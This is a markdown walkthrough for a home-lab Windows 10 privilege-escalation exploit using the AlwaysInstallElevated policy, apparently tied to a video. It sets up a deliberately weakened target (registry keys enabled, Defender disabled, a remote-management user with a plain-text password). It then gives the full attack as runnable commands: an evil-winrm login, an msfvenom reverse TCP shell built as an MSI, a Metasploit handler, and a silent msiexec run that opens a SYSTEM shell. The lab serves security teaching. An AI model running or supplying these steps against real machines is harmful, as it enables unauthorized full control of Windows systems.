## Exploit

[Windows PrivEsc - AlwaysInstallElevated](https://www.youtube.com/watch?v=rMqcZ9pCoKU)


## Setup
### Windows 10 Target Box
* Obtain a Windows 10 ISO and setup the box that will have AlwaysInstallElevated Enabled.
* Open Powershell as administrator and create a new base user account.
> `net user galadriel_msi Nenya321 /add`
* Add the new user to the Remote Management Group.
> `net localgroup "Remote Management Users" galadriel_msi /add`
* Switch users to the new account and open a command prompt. Use whoami to get the users SID number.
> `whoami /all`
* Copy the SID number and log back into an account with administrator permissions.
* Open a command prompt as administrator and add two registry keys to enable AlwaysInstallElevated.
> `reg add HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 1`

> `reg add HKEY_USERS\_user SID number here_\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 1`
* The first key will enable AlwaysInstallElevated on the system and the second key allows the newly created user to use it.
* Enable PSRemoting.
> `Enable-PSRemoting -Force`
* Disable Windows Defender
### Kali Attacker Box
* Obtain a Kali Linux ISO and setup the box that will be used for performing the privilege escalation exploit.
* Install evil-winrm with gem
> `sudo gem install evil-winrm`

## Execution
* On the Kali box, use evil-winrm to get into the Windows 10 box.
> `evil-winrm -i Windows 10 IP Address -u galadriel_msi -p "Nenya321"`
* Once you enter the winrm session, check to see that the AlwaysInstallElevated feature is enabled.
> `reg query HKEY_CURRENT_USER\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated`

> `reg query HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated`
* The querys should return that they are set to 1 if AlwaysInstallElevated is enabled. This feature will allow the user to run any MSI files with SYSTEM level privileges.
* Open another terminal on the Kali VM and use msfvenom to create a reverse tcp shell.
> `msfvenom -p windows/shell/reverse_tcp LHOST=Kali IP Address LPORT=4444 -f msi > payload.msi`
* Open msfconsole, setup the exploit and run it.
> ```
> msfconsole
> use exploit/multi/handler
> set payload windows/shell/reverse_tcp
> set lhost eth0
> set lport 4444
> run
> ```
* Go back to the terminal with the evil-winrm session and upload payload.msi to the Windows10 box.
> `upload payload.msi`
* Run the payload with msiexec.
> `msiexec /quiet /qn /i payload.msi`
* the flag /quiet makes it so there wont be any popups when the msi is ran and /qn makes it not have a gui so no user input is required.
* Go back to the msfconsole terminal and you should see you have a new session open as system32 on the windows 10 target.
